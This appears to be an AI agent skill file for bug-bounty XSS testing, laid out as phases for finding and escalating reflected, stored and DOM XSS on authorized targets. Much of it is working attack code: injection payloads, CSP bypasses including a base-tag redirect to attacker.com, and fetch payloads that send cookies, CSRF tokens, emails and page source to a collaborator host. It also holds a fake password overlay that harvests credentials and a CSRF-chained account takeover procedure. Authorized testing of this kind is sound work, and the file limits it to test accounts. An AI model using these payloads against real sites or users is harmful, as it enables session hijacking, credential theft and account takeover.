---
name: xss-escalation
description: "Invoke this skill when the task is finding and escalating Cross-Site Scripting (XSS) vulnerabilities on an authorized target: reflected, stored, and DOM-based XSS, with escalation paths to session hijacking, credential harvesting via DOM, sensitive data exfiltration from authenticated pages, and account takeover proof. Bug bounty and authorized engagement use only."
---

# XSS Detection and Escalation

Under an **authorized** engagement, find XSS vulnerabilities and prove their real-world impact beyond an alert box. The standing finding quality gates and the adversarial gate apply throughout. Impact proof uses a collaborator endpoint you control — never inject payloads that run against real users' sessions without the program's explicit permission for stored XSS testing against a real victim.

## Boundaries

| Allowed | Prohibited |
|---|---|
| Injecting payloads into your own session and observing execution | Injecting stored XSS payloads into shared/public content that affects real users |
| Proving session hijacking by exfiltrating your own test account's cookie to your collaborator | Using a hijacked session token to access another real user's account |
| Demonstrating credential harvesting by injecting into your own account's profile page | Harvesting credentials from real users |
| Stored XSS proof: inject into content only you view, or use a second test account as the "victim" | Stored XSS proof that requires a real user to load the page |
| Extracting page content (CSRF tokens, sensitive fields) from your own authenticated session | Reading or exfiltrating data from other users' sessions |

For stored XSS where the payload renders in a shared context (public comments, product reviews), report with a self-contained PoC payload and a screenshot of your own session executing it — do not submit payloads that run against real users.

## Phase 1: XSS surface mapping

Identify every reflection point and storage sink:

- [ ] **Reflected**: URL parameters, path segments, search boxes, error messages, 404 pages (URL reflected), HTTP headers reflected in response (`Referer`, `User-Agent` in some admin pages).
- [ ] **Stored**: comment fields, profile bio/username/display name, post/article content, file upload filenames, support ticket bodies, chat/messaging, product reviews, notification messages, admin notes.
- [ ] **DOM-based**: client-side JS reading `location.hash`, `location.search`, `document.referrer`, `postMessage` handlers, `innerHTML`/`document.write` sinks in JS source.
- [ ] **Template injection as XSS vector**: `{{7*7}}` → `49` in Handlebars/Angular/Vue may escalate to XSS via template expression evaluation.
- [ ] **SVG/XML upload**: SVG files with `<script>` tags served with `Content-Type: image/svg+xml`.

## Phase 2: context-aware injection probes

Identify the injection context first, then pick the payload:

### HTML body context

```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<details open ontoggle=alert(1)>
<iframe src="javascript:alert(1)">
```

### HTML attribute context (value reflected inside a tag attribute)

```html
" onmouseover="alert(1)
" autofocus onfocus="alert(1)
"><script>alert(1)</script>
```

### JavaScript string context (reflected inside a JS string literal)

```javascript
'-alert(1)-'
\'-alert(1)//
</script><script>alert(1)</script>
```

### HTML entity / template context

```
&lt;script&gt;alert(1)&lt;/script&gt;   -- check if decoded before rendering
{{constructor.constructor('alert(1)')()}}  -- Angular/Vue expression
${alert(1)}                                -- template literal
```

### URL/`href` context

```
javascript:alert(1)
data:text/html,<script>alert(1)</script>
```

### DOM sink probes (browser DevTools / static JS analysis)

```javascript
// For location.hash sinks:
https://target.com/page#<img src=x onerror=alert(1)>
// For postMessage:
window.opener.postMessage('<img src=x onerror=alert(1)>','*')
```

Use `dalfox` for automated reflected/DOM XSS scanning after manual context identification:

```bash
dalfox url "https://target.example.com/search?q=FUZZ" \
  --cookie "session=<your-session>" \
  --silence --format json -o dalfox_results.json
```

## Phase 3: CSP and filter bypass

If a Content Security Policy blocks inline execution, attempt bypasses before concluding XSS is not exploitable:

- [ ] **JSONP endpoint**: `<script src="https://target.com/api/callback?cb=alert(1)"></script>` — works if the domain is in `script-src` and a JSONP endpoint exists.
- [ ] **Angular/Vue CDN bypass**: if a CDN like `ajax.googleapis.com` is in `script-src`, load a vulnerable AngularJS version: `<script src=//ajax.googleapis.com/ajax/libs/angularjs/1.0.1/angular.js>`.
- [ ] **`unsafe-inline` present**: if `script-src` includes `unsafe-inline`, standard payloads work.
- [ ] **`nonce` bypass**: if nonces are predictable or reused, inject with the known nonce.
- [ ] **DOM clobbering**: overwrite a DOM property used in a `script-src: 'nonce-'` policy via `<form id=x>`.
- [ ] **`base` tag injection**: if `base-uri` is not restricted, `<base href=//attacker.com>` redirects relative script sources.

Document the CSP header and which bypass technique succeeded as part of the finding.

## Phase 4: impact escalation (beyond alert)

An `alert(1)` payload is detection only. Escalate to prove real impact:

### Session hijacking (highest impact for most programs)

Exfiltrate your own test account's session cookie to your collaborator:

```javascript
// Payload: send cookie to your interactsh/Burp collaborator
fetch('https://your-collab.oast.pro/?c='+btoa(document.cookie))
// Or via image:
new Image().src='https://your-collab.oast.pro/?c='+encodeURIComponent(document.cookie)
```

Confirm receipt at the collaborator. Record: the injected payload, the collaborator callback with the cookie value, and the cookie name. Mask the actual session value in the finding body.

### Sensitive DOM data extraction

Read sensitive data visible in the authenticated page and exfiltrate it:

```javascript
// Extract CSRF token
var csrf = document.querySelector('[name=csrf_token]').value;
fetch('https://your-collab.oast.pro/?t='+csrf)

// Extract email/username from DOM
var email = document.querySelector('.user-email').innerText;
fetch('https://your-collab.oast.pro/?e='+encodeURIComponent(email))

// Extract full page source (for admin pages)
fetch('https://your-collab.oast.pro/', {method:'POST', body: document.documentElement.innerHTML})
```

### CSRF token theft → chained account takeover

1. Extract the CSRF token from the DOM with XSS.
2. Use the stolen CSRF token to submit a password-change or email-change request.
3. Proof: the second test account's password/email is changed via the XSS-powered CSRF chain.
4. Reset the victim account after demonstration.

### Credential harvesting via DOM overlay (stored XSS in high-privilege context)

If the XSS fires on a login or re-authentication prompt page:

```javascript
// Overlay a fake password field
document.body.innerHTML += '<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:white;z-index:9999"><form>Password required: <input type=password id=p><button onclick="fetch(\'https://your-collab.oast.pro/?p=\'+document.getElementById(\'p\').value)">OK</button></form></div>'
```

Use this only on your own test session to demonstrate the technique. Record a screen capture as evidence. Never deploy this against real users.

### Account takeover via stored XSS + CSRF (two test accounts)

1. Inject stored XSS payload with account A (attacker).
2. Load the affected page with account B (victim test account).
3. Payload fires in B's session, exfiltrates B's cookie or submits a password-change to your collaborator.
4. Record: injection request (A), victim page load (B), collaborator callback with B's session token.
5. Reset both test accounts.

## Phase 5: DOM XSS with static JS analysis

For DOM-based XSS, use static analysis before browser testing:

- [ ] Download all JS files from the target (from api-recon harvest).
- [ ] Search for dangerous sinks: `innerHTML`, `outerHTML`, `document.write`, `document.writeln`, `eval`, `Function(`, `setTimeout(`, `setInterval(`, `location.href =`, `location.assign(`, `location.replace(`.
- [ ] Trace backward from each sink to find source variables: `location.hash`, `location.search`, `location.href`, `document.referrer`, `window.name`, `postMessage` event data.
- [ ] If a source flows to a sink without sanitization, construct the DOM payload and test in browser DevTools console first.

```bash
# grep for sinks
grep -rn "innerHTML\|document\.write\|eval(" --include="*.js" ./bundle_dir/
# grep for sources
grep -rn "location\.hash\|location\.search\|document\.referrer" --include="*.js" ./bundle_dir/
```

## Tools

| Tool | Use | Notes |
|---|---|---|
| dalfox | Automated reflected/DOM XSS scanning | Available in image; use after manual context mapping |
| interactsh-client | Exfiltration callback for impact proof | `interactsh-client -server oast.pro` |
| curl | Stored XSS injection and verification | Always available |
| grep / ripgrep | Static JS sink and source analysis | `rg` available in image |
| Burp Suite (if available) | DOM Invader for DOM XSS; repeater for context testing | Reference only if available |

## Completion self-check

- [ ] Every reflection point from Phase 1 was tested with context-appropriate payloads.
- [ ] Context was identified before payload selection (HTML body / attribute / JS string / URL).
- [ ] CSP was read and bypass techniques were attempted if `alert(1)` was blocked.
- [ ] Impact was escalated beyond `alert(1)` for every confirmed XSS — at minimum, cookie exfiltration to collaborator.
- [ ] Stored XSS payloads were injected only into content visible to your own session or your second test account.
- [ ] All collaborator callbacks contain masked credential/token values in the finding body; full values in the evidence attachment.
- [ ] Both test accounts were reset to their original state after account-takeover proof.
